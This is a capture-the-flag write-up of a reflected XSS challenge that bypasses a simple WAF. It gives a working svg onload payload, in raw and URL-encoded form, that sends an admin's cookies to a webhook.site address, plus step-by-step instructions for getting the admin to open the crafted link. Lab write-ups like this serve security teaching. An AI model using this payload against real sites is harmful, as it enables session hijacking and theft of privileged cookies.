# **Challenge – Give me more than a simple WAF**

## **Vulnerability**

**Reflected Cross-Site Scripting (XSS) with WAF bypass.**
Although a simple Web Application Firewall (WAF) was introduced to block common XSS keywords such as `script` and `img` (including case variations), the application still reflects unsanitized user input into the page. This allows XSS execution using alternative HTML tags and event handlers.

## **Where**

The vulnerability is present in the **feedback workflow where the admin clicks a user-submitted URL**, in the application hosted at:

```
http://ssof2526.challenges.cwte.me:25252
```

The attacker submits a crafted URL that the admin later opens, triggering the XSS payload.

## **Impact**

An attacker can:

* Bypass the implemented WAF.
* Execute arbitrary JavaScript in the **admin’s browser**.
* Steal the **admin’s cookies**, including the privileged `SECRET` cookie.

This proves that **blacklist-based filtering is ineffective** as an XSS mitigation strategy.

## **Notes**

* The WAF only blocks the keywords `script` and `img`.
* Other valid HTML elements with JavaScript execution capabilities, such as `<svg>`, remain usable.
* The `onload` event handler inside the `<svg>` tag is used to execute JavaScript.
* Cookie exfiltration is performed using `window.location` to redirect the browser to a webhook.
* URL encoding is required to properly inject the payload through the URL parameter.

## **Steps to Reproduce**

1. Prepare a webhook to collect stolen cookies:

   ```
   https://webhook.site/4751c11a-0772-4c92-804f-66c4048d4c44
   ```

2. Craft an XSS payload that **does not use `script` or `img`**, bypassing the WAF:

   ```html
   "><svg/onload=window.location="https://webhook.site/4751c11a-0772-4c92-804f-66c4048d4c44?cookie="+document.cookie>
   ```

3. URL-encode the payload:

   ```
   %22%3E%3Csvg%2Fonload%3Dwindow.location%3D%22https%3A%2F%2Fwebhook.site%2F4751c11a-0772-4c92-804f-66c4048d4c44%3Fcookie%3D%22%2Bdocument.cookie%3E
   ```

4. Construct the final malicious URL:

   ```
   http://ssof2526.challenges.cwte.me:25252/?search=%22%3E%3Csvg%2Fonload%3Dwindow.location%3D%22https%3A%2F%2Fwebhook.site%2F4751c11a-0772-4c92-804f-66c4048d4c44%3Fcookie%3D%22%2Bdocument.cookie%3E
   ```

5. Submit this URL through the **feedback form URL input**, which the admin later reviews.

6. When the **admin clicks the malicious URL**, the `<svg>` tag loads and triggers the `onload` event.

7. The browser executes:

   ```js
   window.location = "https://webhook.site/... ?cookie=" + document.cookie;
   ```

   redirecting the admin to the webhook with his cookies appended.

8. Inspect the webhook logs and extract the **admin’s `SECRET` cookie**.

9. Submit the extracted value as the challenge flag.